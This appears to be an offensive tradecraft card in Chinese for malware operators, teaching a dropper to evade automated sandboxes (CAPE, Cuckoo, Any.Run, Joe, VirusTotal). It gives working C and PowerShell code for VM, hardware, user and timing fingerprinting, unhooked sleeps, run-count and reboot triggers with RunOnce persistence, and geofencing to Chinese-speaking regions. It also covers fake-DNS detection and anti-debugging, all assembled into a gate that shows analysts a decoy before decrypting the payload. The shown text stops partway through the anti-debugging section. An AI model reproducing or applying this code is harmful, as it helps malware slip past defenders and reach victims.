# ANTI-SANDBOX — 反沙箱与对抗自动化分析作战卡

本卡定位：面向载荷投递方的落地前工程层，解决"一份 dropper 在 Cuckoo/CAPE/Any.Run/Joe/微步/VT 里跑完 3-10 分钟后还剩什么行为"——每条给检测原理、绕过代码、判据三件事。
本卡定位：按 检测面 → 环境指纹 → 交互 → 延迟触发 → 网络规避 → 反调试 → 载荷分层 → 自测 → 存活率 九段展开，判据一律写成"某 API/命令返回某值则 PASS 或 FAIL"。
本卡定位：验收标准只有一条——本地 CAPE 跑一遍，报告里能看出"检查阶段（零载荷行为）"与"执行阶段（出网/落地/注入）"两段分隔。
```
卡 ID   : ANTI-SANDBOX          域        : post-exp-ops / anti-sandbox
覆盖    : 39 条（检测面 3 / 环境指纹 6 / 交互 4 / 延迟触发 6 / 网络 6 / 反调试 6 / 载荷 4 / 自测 2 / 边界 2）
依赖    : CAPE · Cuckoo3 · speakeasy-emulator · Qiling · capa · FLOSS · YARA · inetsim · Suricata · x64dbg
          PowerShell 5.1/7 · wmic · Get-CimInstance · cpuid · rdtsc · whois(RADB) · dig · RDAP · ip-api
判据图例: 【真机通过】物理机 PASS、沙箱 FAIL ／【沙箱失败】本地 CAPE 上 FAIL 且不进执行阶段 ／【已被对抗】沙箱已反制
```
| 段 | 内容 | 条目 | 段 | 内容 | 条目 |
|---|---|---|---|---|---|
| 一 | 沙箱的检测面 | 1–3 | 六 | 反调试与反分析 | 26–31 |
| 二 | 环境指纹 | 4–9 | 七 | 载荷层面的规避 | 32–35 |
| 三 | 交互检测 | 10–13 | 八 | 判据与自测 | 36–37 |
| 四 | 延迟与触发 | 14–19 | 九 | 现实边界 | 38–39 |
| 五 | 网络与域名规避 | 20–25 | | | |
---
# 一、沙箱的检测面
## 1. 主流沙箱的行为差异
**检测原理**：能看见什么由三件事决定——超时窗口、是否有人工交互、hook 的层次。
| 沙箱 | 超时 | 交互 | 观测手段 | 实际威胁 |
|---|---|---|---|---|
| Cuckoo3 | 60–120 s | 无 | cuckoomon.dll 用户态 hook + pcap + 落盘 diff | 低，窗口短、hook 好绕 |
| CAPE | 200–300 s | 无 | 同 Cuckoo + 内存 payload dump + 配置提取 + MITM | 中，能 dump 解密后的内存载荷 |
| Any.Run | 60 s 免费 / 300 s+ 付费 | **有人真点** | 全量 ETW + pcap + 内存扫描 | 高，交互模式打掉全部交互检测 |
| Joe Sandbox | 480 s+ | 半自动 | 混合静态+动态+多引擎 YARA+反混淆 | 高，时长足以等穿 Sleep |
| 微步云沙箱 | 200 s + 人工 | 有 | 真机集群 + 国内情报 + 人工二次分析 | 高，真机绕开全部 VM 指纹 |
| VirusTotal | 不限时 | 无 | 多引擎静态 + 多个行为沙箱 | 极高，一提交即长期可查 |
```powershell
cape.py -t 1 -f sleep_probe.exe --timeout 600 && jq '.behavior.duration, .info.started, .info.ended' reports/1/report.json   # 量自己的窗口：只 Sleep 的探针
```
**判据**：`behavior.duration < 180` 时 `Sleep(300s)` 之后的动作在免费沙箱里根本不执行——这类载荷对 Cuckoo/免费 Any.Run 存活率最高；目标若是 Joe/微步（480 s+），Sleep 类手法归零。
## 2. 它们看什么：五条观测面
**检测原理**：判定不看代码多花，看五个序列——API 调用序列、网络、落盘、注册表、进程树。
```bash
jq '.behavior.processes[].calls[]|{api,category,arguments}' reports/1/report.json | head -100  # 1 API
jq '.network.hosts, .network.domains, .network.http[]'      reports/1/report.json             # 2 网络
jq '.dropped[]|{name,sha256,guest_paths}'                   reports/1/report.json             # 3 落盘
jq '.behavior.summary.write_keys[]'                         reports/1/report.json             # 4 注册表
jq '.behavior.processtree'                                  reports/1/report.json             # 5 进程树
```
**绕过动作**：敏感调用搬进被注入的宿主进程（进程树变干净）；改成回调执行（序列无 `CreateThread`）；落盘推到重启后的 RunOnce；注册表写 `HKCU\Software\Classes\CLSID\{随机GUID}` 而非 `Run`。
**判据**：CAPE `behavior.summary` 只出现 `regkey_written`、无 `file_written`/`http` = stage1 干净；`VirtualAlloc`+`CreateThread` 同进程连发必被主防抓。
## 3. 沙箱的共性弱点
**检测原理**：四个结构性弱点在任何商业沙箱上都成立：① 时间短 3-10 分钟（微步 200s、Joe 480s、VT 行为段更短）② 单机，无域环境/内部共享/第二台主机 ③ 无交互，没人真用这台机器（Any.Run Interactive 例外）④ 固定网络，NAT + inetsim/DNS 伪造 + 单一出口 IP。
```c
if (uptime_min() < 30 || !domain_joined() || !user_has_history() || egress_is_datacenter())
    return decoy();                      // 只做无害动作，让报告看起来"这不是恶意"
```
**判据**：`③无交互` 已被 Any.Run 交互模式与微步人工补上，交互检测（10–13）只在非交互沙箱上有效；有人值守的沙箱靠 `②单机`（域环境 gate）与 `④固定网络`（ASN/GeoIP gate）兜底。
---
# 二、环境指纹
## 4. 硬件指纹：核数 / 内存 / 磁盘
**检测原理**：沙箱为跑量压缩资源，物理办公机不会有 1 核 2 GB。
```c
int hw_sandbox(void) {                                  // cl /O2 hw_check.c
    SYSTEM_INFO si; GetSystemInfo(&si);
    MEMORYSTATUSEX ms={.dwLength=sizeof(ms)}; GlobalMemoryStatusEx(&ms);
    ULARGE_INTEGER f,tot,tf; GetDiskFreeSpaceExA("C:\\",&f,&tot,&tf);
    return (si.dwNumberOfProcessors<2)+(ms.ullTotalPhys<(2ULL<<30))+(tot.QuadPart<(60ULL<<30)) >= 2;
}
```
```powershell
Get-CimInstance Win32_Processor | Select NumberOfCores,NumberOfLogicalProcessors,MaxClockSpeed
Get-CimInstance Win32_ComputerSystem | Select TotalPhysicalMemory; wmic diskdrive get Model,Size /value
```
**判据**：函数返回 1 →【沙箱失败】。真办公机 cores ≥ 4、RAM ≥ 8 GB、C 盘 ≥ 256 GB；只看核数会被"加核"反制打掉，三项必须一起算。
## 5. 虚拟机指纹：SMBIOS / 注册表 / MAC / Model
**检测原理**：虚拟化层把厂商串写进 SMBIOS 与注册表，网卡 OUI 也是厂商固定段。
```powershell
systeminfo | findstr /i "Hyper-V 系统型号 System Model"
reg query "HKLM\HARDWARE\DESCRIPTION\System\BIOS" /v SystemManufacturer
Get-CimInstance Win32_ComputerSystem | Select Manufacturer,Model
Get-NetAdapter | Select Name,MacAddress,InterfaceDescription
```
```c
int vm_fp(void) {
    int r=0,cpu[4]; __cpuid(cpu,1); r+=(cpu[2]>>31)&1;                       // hypervisor present
    HKEY k; char b[256]; DWORD n=sizeof(b);
    if (!RegOpenKeyExA(HKLM,"HARDWARE\\DESCRIPTION\\System\\BIOS",0,KEY_READ,&k)) {
        if (!RegQueryValueExA(k,"SystemManufacturer",0,0,(LPBYTE)b,&n) &&
            (strstr(b,"VMware")||strstr(b,"innotek")||strstr(b,"QEMU")||strstr(b,"Xen"))) r++;
        RegCloseKey(k); }
    IP_ADAPTER_INFO ai[16]; DWORD sz=sizeof(ai);
    if (!GetAdaptersInfo(ai,&sz)) for (PIP_ADAPTER_INFO p=ai;p;p=p->Next) { BYTE *m=p->Address;
        if ((m[0]==0&&m[1]==0x0C&&m[2]==0x29)||(m[0]==0&&m[1]==0x50&&m[2]==0x56)||   // VMware
            (m[0]==8&&m[1]==0&&m[2]==0x27)||(m[0]==0x52&&m[1]==0x54&&m[2]==0)||      // VBox/QEMU
            (m[0]==0&&m[1]==0x15&&m[2]==0x5D)) r++; }                                // Hyper-V
    return r;
}
```
**判据**：`r >= 2` →【沙箱失败】。真机沙箱会把 SMBIOS 改成 Dell/Lenovo，但 CPUID hypervisor 位与 MAC OUI 很难同时改干净，所以按"两项同时命中"判；`Win32_ComputerSystem.Model` 为 `VirtualBox`/`VMware Virtual Platform`/`Virtual Machine` 单独命中即 FAIL。
## 6. 进程与文件指纹
**检测原理**：沙箱 agent 必须常驻 guest，常驻就有进程名、模块名、路径。
```powershell
$names='vboxservice','vmtoolsd','VBoxTray','qemu-ga','wireshark','dumpcap','procmon','procexp',
        'ProcessHacker','x32dbg','x64dbg','ida64','fiddler','inetsim','analyzer'
Get-Process -ErrorAction 0 | Where { $names -contains $_.ProcessName } | Select ProcessName,Id,Path
'C:\cuckoo','C:\agent','C:\cape','C:\sandbox','C:\analysis','C:\Python27' | Where { Test-Path $_ }; Get-CimInstance Win32_Service | Where { $_.PathName -match 'vbox|vmware|qemu|cuckoo' } | Select Name,PathName
```
```c
static int module_fp(void) {                 // 沙箱给每个进程注入 cuckoomon.dll：走 PEB 模块链
    PPEB peb=(PPEB)__readgsqword(0x60);
    for (PLIST_ENTRY e=peb->Ldr->InMemoryOrderModuleList.Flink; e!=&peb->Ldr->InMemoryOrderModuleList; e=e->Flink) {
        PUNICODE_STRING s=CONTAINING_RECORD(e,LDR_DATA_TABLE_ENTRY,InMemoryOrderLinks)->FullDllName;
        if (wcsstr(s->Buffer,L"cuckoomon")||wcsstr(s->Buffer,L"sbiedll")||wcsstr(s->Buffer,L"api_log")) return 1; }
    return 0;
}
```
**判据**：`vboxservice`/`vmtoolsd`/`qemu-ga` 任一在跑、`C:\cuckoo` 或 `C:\agent` 存在、PEB 链命中 `cuckoomon`/`sbiedll` → 任一即【沙箱失败】。`python.exe` 单独存在只算半个证据。
## 7. 用户与主机名指纹
**检测原理**：沙箱镜像做一次跑万次，用户名与主机名固定，且该用户从没用过这台机器。
```powershell
$bad='sandbox','virus','malware','test','admin','user','analyst','cuckoo','vmware','maltest','win7','win10'
$bad | Where { $env:USERNAME -like "*$_*" -or $env:COMPUTERNAME -like "*$_*" }
(Get-ChildItem "$env:APPDATA\Microsoft\Windows\Recent" -ErrorAction 0).Count     # 最近文件
(Get-ChildItem "$env:USERPROFILE\Desktop","$env:USERPROFILE\Downloads" -ErrorAction 0).Count
Get-CimInstance Win32_UserAccount -Filter "LocalAccount=True" | Select Name,SID
```
**判据**：主机名/用户名命中黑词 + `Recent < 5` + `Desktop < 3` →【沙箱失败】；真机 `Recent` 200+、`Desktop` 10+、`Downloads` 20+ →【真机通过】。Any.Run 的目录看着正常，但 `Recent` 里 LNK 时间戳仍是镜像创建时间（见 8）。
## 8. 时间指纹：uptime / NTP 偏差 / 创建时间聚类
**检测原理**：快照还原重置 uptime，也让系统文件的创建时间聚在同一秒。
```powershell
[int]((Get-Date)-(Get-CimInstance Win32_OperatingSystem).LastBootUpTime).TotalMinutes   # uptime 分钟
w32tm /stripchart /computer:time.windows.com /samples:1 /dataonly                       # 与 NTP 偏差
Get-ChildItem C:\Windows\System32\*.dll | Group-Object { $_.CreationTime.ToString('yyyy-MM-dd HH') } |
    Sort-Object Count -Descending | Select-Object -First 3 Count,Name
```
```c
ULONGLONG up_min = GetTickCount64() / 60000ULL;      // 低层读法，绕开 WMI
```
**判据**：uptime < 10 min →【沙箱失败】；NTP 偏差 > 5 min →【沙箱失败】（时钟被冻结/快进）；`System32` 里 300+ 个 DLL 创建时间落在同一小时 →【沙箱失败】（镜像重打时间戳）。
## 9. 完整环境检查脚本（PowerShell + bash）
**检测原理**：把 4–8 合并成一个脚本，输出一行 `VERDICT=PASS|FAIL score=N`，载荷只读这一行。
```powershell
# powershell -nop -ep bypass -f envcheck.ps1
$s=0; $why=@()
if (((Get-CimInstance Win32_Processor)|Measure NumberOfCores -Sum).Sum -lt 2) { $s++; $why+='cores' }
if ((Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory -lt 2GB)     { $s++; $why+='ram' }; if ((Get-CimInstance Win32_LogicalDisk -Filter "DeviceID='C:'").Size -lt 60GB) { $s++; $why+='disk' }
if ([int]((Get-Date)-(Get-CimInstance Win32_OperatingSystem).LastBootUpTime).TotalMinutes -lt 10) { $s++; $why+='uptime' }
$b=Get-ItemProperty 'HKLM:\HARDWARE\DESCRIPTION\System\BIOS' -ErrorAction 0
if ("$($b.SystemManufacturer)$($b.SystemProductName)" -match 'VMware|innotek|VirtualBox|QEMU|Xen') { $s++; $why+='smbios' } if ((Get-CimInstance Win32_ComputerSystem).Model -match 'Virtual|VMware|VirtualBox') { $s++; $why+='model' }
if (Get-NetAdapter | Where MacAddress -match '^00[-:]0C[-:]29|^00[-:]50[-:]56|^08[-:]00[-:]27|^52[-:]54[-:]00') { $s++; $why+='mac' }; if (Get-Process -ErrorAction 0 | Where { 'vboxservice','vmtoolsd','qemu-ga','analyzer' -contains $_.ProcessName }) { $s++; $why+='proc' }
if ('C:\cuckoo','C:\agent','C:\cape' | Where { Test-Path $_ }) { $s++; $why+='path' }; if ($env:COMPUTERNAME -match 'sandbox|virus|malware|test|analyst|cuckoo') { $s++; $why+='host' }
if ((Get-ChildItem "$env:APPDATA\Microsoft\Windows\Recent" -ErrorAction 0).Count -lt 5) { $s++; $why+='recent' }
"VERDICT=$(if($s -ge 3){'FAIL'}else{'PASS'}) score=$s why=$($why -join ',')"
```
```bash
#!/usr/bin/env bash     # envcheck.sh：Linux 分析机 / Cuckoo host / inetsim 网关
s=0; why=()
[[ $(nproc) -lt 2 ]] && { s=$((s+1)); why+=cores; }
[[ $(awk '/MemTotal/{print int($2/1024)}' /proc/meminfo) -lt 2048 ]] && { s=$((s+1)); why+=ram; }; [[ $(awk '{print int($1*512/1073741824)}' /proc/partitions|sort -n|tail -1) -lt 60 ]] && { s=$((s+1)); why+=disk; }
[[ $(awk '{print int($1/60)}' /proc/uptime) -lt 10 ]] && { s=$((s+1)); why+=uptime; }; systemd-detect-virt -q && { s=$((s+1)); why+=virt; }
cat /sys/class/dmi/id/{sys_vendor,product_name} 2>/dev/null|grep -qi 'QEMU\|VMware\|innotek' && { s=$((s+1)); why+=dmi; }; ip -o link|grep -qiE '52:54:00|08:00:27|00:0c:29|00:50:56' && { s=$((s+1)); why+=mac; }
pgrep -f 'inetsim|cuckoo|analyzer\.py|tcpdump|suricata' >/dev/null && { s=$((s+1)); why+=proc; }; echo "VERDICT=$([[ $s -ge 3 ]]&&echo FAIL||echo PASS) score=$s why=$(IFS=,;echo "${why[*]}")"
```
**判据**：`score >= 3` 即 FAIL。物理办公机实测 `score=0~1`，Cuckoo/CAPE 默认镜像 `score=7~9`；验收就是同一份脚本在宿主与本机各跑一次，两行分别落在 `FAIL score>=7` 与 `PASS score<=1`。
---
# 三、交互检测
## 10. 鼠标移动 / 键盘输入检测
**检测原理**：沙箱无真人，光标恒定；自动化工具移动光标会带 `LLMHF_INJECTED` 标记。
```c
POINT p[3]; for (int i=0;i<3;i++) { GetCursorPos(&p[i]); Sleep(200); }
if (p[0].x==p[1].x && p[1].x==p[2].x && p[0].y==p[2].y) return 1;       // 无真人
static int g_inj;
LRESULT CALLBACK LLMouse(int n,WPARAM w,LPARAM l) {                     // 低级钩子读注入标志
    MSLLHOOKSTRUCT *m=(MSLLHOOKSTRUCT*)l;
    if (m->flags & LLMHF_INJECTED) g_inj++;                             // SetCursorPos/SendInput/AutoIt
    return CallNextHookEx(0,n,w,l); }
```
**判据**：3 次采样坐标全等 →【沙箱失败】；10 秒内 `g_inj > 0` 且无 `LLKHF_INJECTED==0` 的真实按键 →【沙箱失败】。真实用户 10 秒内 ≥ 5 个不同坐标、相邻位移有抖动；Any.Run Interactive 有真人，本项 PASS，须靠 5/7/12 兜底。
## 11. 窗口数量 / 前台窗口标题
**检测原理**：办公机同时有十几个可见窗口，前台在浏览器/IM/编辑器之间切换；沙箱快照只有 `Program Manager`。
```c
static int g_wins;
BOOL CALLBACK EnumProc(HWND h,LPARAM l) { if (IsWindowVisible(h)&&GetWindowTextLengthA(h)>0) (*(int*)l)++; return TRUE; }
EnumWindows(EnumProc,(LPARAM)&g_wins);
char t[256]={0}; GetWindowTextA(GetForegroundWindow(),t,256);            // 前台标题
```
```powershell
Get-Process | Where MainWindowTitle | Select ProcessName,MainWindowTitle
```
**判据**：可见有标题窗口 < 5、前台标题空或 `Program Manager`、无浏览器/IM 进程 →【沙箱失败】。真机窗口 ≥ 10，前台是 `chrome`/`msedge`/`WeChat`/`explorer`。
## 12. 用户空闲时间
**检测原理**：`GetLastInputInfo` 返回最后一次真实输入的 tick，沙箱里它恒定或恒为 0（被 hook）。
```c
LASTINPUTINFO li={.cbSize=sizeof(li)}; GetLastInputInfo(&li); DWORD idle_ms = GetTickCount() - li.dwTime;    // 真实用户 < 300000；沙箱恒 0 或恒 > 86400000
```
**判据**：`idle_ms == 0` 连采 3 次（hook 特征）或 `idle_ms > 86400000` →【沙箱失败】。与 10 交叉：`idle` 小但 `g_inj > 0` = 沙箱在模拟输入。
## 13. 屏幕分辨率 / 显示器数量
**检测原理**：沙箱默认 1024x768 单屏 32bpp、无 EDID；办公机 1920x1080 起步，笔记本还有内屏。
```c
int w=GetSystemMetrics(SM_CXSCREEN),h=GetSystemMetrics(SM_CYSCREEN),mon=GetSystemMetrics(SM_CMONITORS); DEVMODEA dm={.dmSize=sizeof(dm)}; EnumDisplaySettingsA(NULL,ENUM_CURRENT_SETTINGS,&dm);   // 宽/高/刷新率
```
```powershell
Get-CimInstance -Namespace root\wmi -ClassName WmiMonitorID -ErrorAction 0 | Select @{n='Mfg';e={[char[]]$_.ManufacturerName -join ''}}
```
**判据**：`1024x768`/`800x600`、或 `mon == 1` 且 `WmiMonitorID` 为空、或 `dmDisplayFrequency == 1` →【沙箱失败】。真机 ≥ 1920x1080 且 `WmiMonitorID` 读出厂商串（`DEL`/`LEN`/`SAM`）。
---
# 四、延迟与触发
## 14. 睡眠绕过
**检测原理**：沙箱 hook `Sleep`/`NtDelayExecution` 把等待压到 0，用未被 hook 的等待原语就能睡满真实时间。
```c
typedef NTSTATUS (NTAPI *pNtDelay)(BOOLEAN,PLARGE_INTEGER);                  // ① 直接走 ntdll
pNtDelay f=(pNtDelay)GetProcAddress(GetModuleHandleA("ntdll.dll"),"NtDelayExecution");
LARGE_INTEGER d; d.QuadPart=-3000000000LL; f(FALSE,&d);                      // 负=相对 → 300 秒
HANDLE e=CreateEventA(NULL,TRUE,FALSE,NULL); WaitForSingleObject(e,300000);  // ② 等永不复位的 event
SetTimer(NULL,1,300000,NULL); MSG m; while (GetMessageA(&m,NULL,0,0)) { DispatchMessageA(&m); break; } // ③ 计时器 + 消息循环
CreateTimerQueueTimer(&h,NULL,cb,NULL,300000,0,0);                           // ④ 线程池计时器
```
**判据**：`NtDelayExecution` 返回后 `GetTickCount64()` 增量 ≥ 请求值 95% →【真机通过】；< 90% = 睡眠被篡改，立即 FAIL 或转 decoy。CAPE 默认 hook `Sleep`，未 hook 直接 `NtDelayExecution`，`--timeout 600` 才能看到后续行为。
## 15. 时间加速检测
**检测原理**：快进时间的沙箱改 `GetTickCount`/`GetLocalTime`，但 `rdtsc` 与 `QueryPerformanceCounter` 走别的路径，三者对不上就是被改过。
```c
LARGE_INTEGER q1,q2,fq; QueryPerformanceFrequency(&fq);
QueryPerformanceCounter(&q1); unsigned long long t1=__rdtsc(); Sleep(2000);
QueryPerformanceCounter(&q2); unsigned long long t2=__rdtsc();
double qpc_s=(double)(q2.QuadPart-q1.QuadPart)/fq.QuadPart, tsc_s=(double)(t2-t1)/tsc_hz();
if (qpc_s<1.8 || qpc_s>2.6) return 1;                 // Sleep 被压缩
if (fabs(qpc_s-tsc_s) > 0.2*qpc_s) return 1;          // 两者之一被 hook
```
**判据**：`qpc_s` 偏离 2.0 s 超过 ±30% →【沙箱失败】；`qpc_s` 与 `tsc_s` 相差 > 20% →【沙箱失败】。`tsc_hz` 用两次 QPC 之间的 rdtsc 差标定；物理机偏差 < 1%，这是判断"沙箱是否快进时间"的唯一可靠信号。
## 16. 多次运行才触发
**检测原理**：沙箱每份样本只跑一次（少数两次），把条件设成"第 3 次"就天然过滤。
```c
HKEY k; DWORD cnt=0,sz=sizeof(cnt),disp; RegCreateKeyExA(HKCU,"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\CLSID\\{6F2A1B40-9C31-4F7E-8D22-1A0B3C5D7E90}",
                0,NULL,0,KEY_ALL_ACCESS,NULL,&k,&disp);
if (RegQueryValueExA(k,"n",0,NULL,(LPBYTE)&cnt,&sz)!=ERROR_SUCCESS) cnt=0;
RegSetValueExA(k,"n",0,REG_DWORD,(BYTE*)&++cnt,sizeof(cnt)); RegCloseKey(k);
if (cnt < 3) return 0;                                // 前两次静默，第三次才动
```
**判据**：CAPE 第 1 次报告只有 `regkey_written`、无 `http`/`file_written`，同一份样本喂 3 次后第 3 次出现 stage2 回连 → 设计成立【沙箱失败】。VT 长期留存多次提交结果，样本被反复上传时本项失效。
## 17. 特定日期 / 时间触发
**检测原理**：本地时钟可被沙箱随意设置，用 TLS 响应头的 `Date` 当头取可信时间。
```powershell
$d=(Invoke-WebRequest https://www.microsoft.com -Method Head -UseBasicParsing).Headers.Date
$t=[datetime]::Parse($d)                                     # 不经本地时钟
if ($t.DayOfWeek -in 'Saturday','Sunday' -or $t.Hour -lt 9 -or $t.Hour -ge 18 -or $t -lt '2026-03-01') { exit }
```
```c
FILETIME ft; GetSystemTimeAsFileTime(&ft);    // 交叉校验：系统时间早于本 PE 编译时间 → 时钟被回拨
```
**判据**：TLS `Date` 与本地 `GetSystemTime` 相差 > 1 天 →【沙箱失败】（快照时钟陈旧）；落在触发窗口外 → FAIL。沙箱快照时间常停在数月前，"日期 >= 未来某天"是最省事的 gate。
## 18. 需要重启才触发
**检测原理**：自动化沙箱几乎不重启，把执行推到下一次开机就越过整段观测窗口。
```c
const char *cmd="\"C:\\ProgramData\\Microsoft\\Sync\\svc.exe\" --resume";
RegSetKeyValueA(HKCU,"Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce","WindowsSync",REG_SZ,cmd,strlen(cmd)+1);
MoveFileExA("C:\\ProgramData\\Microsoft\\Sync\\stage1.tmp",NULL,MOVEFILE_DELAY_UNTIL_REBOOT);  // 重启时自删
// 重启判定：存 LastBootUpTime，下次启动比对，不同则说明真重启过
```
```powershell
$cur=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime
$p='HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\CLSID\{6F2A1B40-9C31-4F7E-8D22-1A0B3C5D7E90}'
$old=(Get-ItemProperty $p -Name boot -ErrorAction 0).boot
if (-not $old -or $old -ne $cur) { Set-ItemProperty $p -Name boot -Value $cur; exit }   # 首次只登记
```
**判据**：CAPE 报告只出现 `RunOnce` 键写入、无网络与载荷行为 →【沙箱失败】（设计正确）；真机重启后 `--resume` 分支 30 秒内出网 →【真机通过】。`schtasks /sc onstart /ru SYSTEM` 同理，沙箱里同样不执行。
## 19. Gate 总装：把 4–18 拼成一个门
**检测原理**：单项都可被对抗，加权投票不可。
```c
int score = hw_sandbox()+vm_fp()+proc_fp()+user_fp()+time_fp()+interact_fp();
if (score >= 3) { decoy(); return 0; }          // 弹"文件损坏"对话框并退出
if (!sleep_verify(300)) return 0;               // 14：真实睡 300 s
if (!run_counter_at_least(3)) return 0;         // 16
if (!net_ok()) return 0;                        // 20–25
payload_decrypt_and_run();                      // 32–35
```
**判据**：本地 CAPE（`--timeout 600`）必须命中 `decoy` 分支、`behavior.summary` 只有 `dialog`/`regkey_written` 而无出网；同一份载荷在客户办公机 `score` 必须 0–2 并走完 `payload` 分支。两边都验过，门才算装好。
---
# 五、网络与域名规避
## 20. 沙箱出网 IP 段
**检测原理**：沙箱出口是固定的几个数据中心段，落在段内就不动。
| 沙箱 | 出口 ASN | 已知段（提交前按 ASN 复核） |
|---|---|---|
| Any.Run | AS200242（ANYRUN） | 185.204.0.0/22、91.240.118.0/24 |
| Joe Sandbox Cloud | AS24940（Hetzner）等 | 46.4.0.0/16 内单 IP，按 ASN 拉 |
| CAPE / Cuckoo 自建 | 私有 | 10.0.2.0/24（VBox NAT）、192.168.56.0/24 |
| 微步云沙箱 | 国内 IDC（电信/联通/BGP） | 按 ASN 现场拉 |
| VirusTotal 行为段 | 各引擎回传，不固定 | 靠行为差异识别，不靠 IP |
```bash
whois -h whois.radb.net -- '-i origin AS200242' | grep -E '^route(6)?:'   # 1 ASN→前缀
dig +short 200242.asn.cymru.com TXT                                       # 2 Team Cymru
dig +short 4.3.2.1.origin.asn.cymru.com TXT                               # 3 IP→ASN
curl -s "https://ipinfo.io/AS200242/json" | jq -r '.prefixes[]'            # 4 ipinfo
```
**判据**：对端 IP 落在自维护的沙箱 ASN 黑名单 → FAIL 不连。黑名单以 ASN 为键、前缀为值，每周用上面四条命令刷新；只信硬编码 IP 列表的三个月后必然过期。
## 21. 域名年龄检测
**检测原理**：新注册域名是一次性投递域名，目标企业域名都有几年历史；查不到注册时间本身就是强信号。
```bash
curl -s "https://rdap.verisign.com/com/v1/domain/example.com" | jq -r '.events[]|select(.eventAction=="registration")|.eventDate'; curl -s "https://rdap.org/domain/example.com" | jq -r '.events[]|.eventAction+" "+.eventDate'
```
```powershell
$r=Invoke-RestMethod "https://rdap.verisign.com/com/v1/domain/$dom"
$age=((Get-Date)-[datetime]$r.events.Where({$_.eventAction -eq 'registration'}).eventDate).TotalDays
if ($age -lt 30) { exit }        # 新域名不连
```
**判据**：注册 < 30 天 → FAIL。对抗：把 C2 挂在老域名（抢注过期域名、SaaS 子域）上时本项失效，靠 22 的 ASN 与托管标记兜底。
## 22. GeoIP / ASN 检测
**检测原理**：沙箱跑在云上，目标客户在办公网；云厂商 ASN 与托管标记是最稳的一道。
```powershell
$o=Invoke-RestMethod "http://ip-api.com/json/?fields=countryCode,asn,org,hosting,proxy"
if ($o.hosting -or $o.proxy) { exit }                                                       # 数据中心/代理出口
if ($o.org -match 'Amazon|Google|Microsoft|Hetzner|OVH|DigitalOcean|Vultr|Tencent|Alibaba') { exit }
if ($o.countryCode -notin 'CN','HK','TW','SG') { exit }                                       # 只对目标国家执行
```
```bash
curl -s "http://ip-api.com/json/?fields=status,countryCode,asn,org,hosting,proxy"; curl -s "https://ipinfo.io/json" | jq -r '.org, .country'
```
**判据**：`hosting == true` 或 `org` 命中云厂商 → FAIL；国家不在目标清单 → FAIL。办公网出口实测 `hosting == false`，`org` 是运营商或企业名。
## 23. DNS 查询模式（沙箱 DNS 是伪造的）
**检测原理**：沙箱为了让样本"能解析"任何域名，用 inetsim/fake DNS 返回固定 IP，于是 NXDOMAIN 不生效。
```c
GetAdaptersAddresses(AF_INET,0,NULL,buf,&len);            // ① 解析器地址：内网 DNS vs 网关/8.8.8.8
char q[64]; sprintf(q,"%08x%08x.invalid",GetTickCount(),(unsigned)__rdtsc());
if (gethostbyname(q) != NULL) return 1;                   // ② 假 DNS：随便什么都解析成功
// ③ 回调 oracle：<victim_id>.t.example.com 只在查询真到达自己的 NS 时才继续
```
```bash
jq -r '.network.dns[]|"\(.request) -> \(.answers[].data // "NXDOMAIN")"' reports/1/report.json
dig +short @$RESOLVER -t A nonexistent-$(date +%s).invalid
```
**判据**：`gethostbyname(<随机>.invalid)` 返回非空 →【沙箱失败】；解析器是 `10.0.2.3`/`192.168.56.1`/`8.8.8.8` 而主机名在办公域内 →【沙箱失败】；回调未到达自己的 NS → 网络被拦，不继续。
## 24. 只连特定国家的目标
**检测原理**：目标的地理定位同时暴露在语言、时区、键盘布局三处，沙箱镜像默认 en-US/UTC。
```c
LANGID ui=GetUserDefaultUILanguage();                     // 0x0804=zh-CN, 0x0404=zh-TW
TIME_ZONE_INFORMATION tz; GetTimeZoneInformation(&tz);    // Bias=-480 → UTC+8
HKL kb=GetKeyboardLayout(0);                              // 低字 0x0804 = 中文键盘
if ((ui&0xff)!=0x04 && (ui&0xff)!=0x09) return 1;
if (tz.Bias != -480) return 1;
```
**判据**：`Bias != -480` 或 UI 语言非中文 → FAIL。沙箱镜像常是 en-US + UTC，命中率接近 100%；微步镜像已本地化为 zh-CN + UTC+8，此时靠 22（ASN）与 23（DNS）兜底。
## 25. 网络环境自检总装
**检测原理**：把 20–24 串成一次带超时的自检，任一失败即静默退出。
```powershell
function Test-NetGate {
  $r=@{ok=$true; why=@()}
  try { $ip=Invoke-RestMethod 'http://ip-api.com/json/?fields=countryCode,asn,org,hosting,proxy' -TimeoutSec 8
        if ($ip.hosting -or $ip.proxy) { $r.ok=$false; $r.why+='datacenter' }
        if ($ip.countryCode -notin 'CN','HK','TW') { $r.ok=$false; $r.why+='geo' } } catch { $r.ok=$false; $r.why+='noinet' }
  $rand=-join ((1..16)|%{'{0:x}'-f(Get-Random -Max 16)})
  try { Resolve-DnsName "$rand.invalid" -ErrorAction Stop | Out-Null; $r.ok=$false; $r.why+='fakedns' } catch {}
  if ((Get-TimeZone).BaseUtcOffset.TotalMinutes -ne 480) { $r.ok=$false; $r.why+='tz' }; $r }
$g=Test-NetGate; if (-not $g.ok) { Start-Sleep 3; exit }
```
```c
int net_ok(void) {                       // C 侧等价顺序
    TIME_ZONE_INFORMATION tz; GetTimeZoneInformation(&tz); if (tz.Bias != -480) return 0;
    if (asn_is_datacenter(public_ip())) return 0; if (rand_invalid_resolves()) return 0;
    return callback_reached();           // 预埋的唯一子域
}
```
**判据**：`$g.ok == $false` → 不连。CAPE 上必然命中 `datacenter`+`geo`+`fakedns` 三项，办公机三项都不命中；自检总耗时 ≤ 12 s（`TimeoutSec 8` 兜住挂死），超过说明网络被中间设备拦。
---
# 六、反调试与反分析
## 26. IsDebuggerPresent / CheckRemoteDebuggerPresent / NtQueryInformationProcess
**检测原理**：调试器设置 PEB 与内核侧标志，这三个 API 读的就是这些标志。
```c
BOOL dbg=FALSE; CheckRemoteDebuggerPresent(GetCurrentProcess(),&dbg); if (dbg) exit(0);
typedef NTSTATUS (NTAPI *pNQIP)(HANDLE,ULONG,PVOID,ULONG,PULONG);
pNQIP q=(pNQIP)GetProcAddress(GetModuleHandleA("ntdll.dll"),"NtQueryInformationProcess");
DWORD port=0,ret=0,flags=1,obj=0;
q(GetCurrentProcess(),7,   &port, sizeof(port), &ret);    // ProcessDebugPort
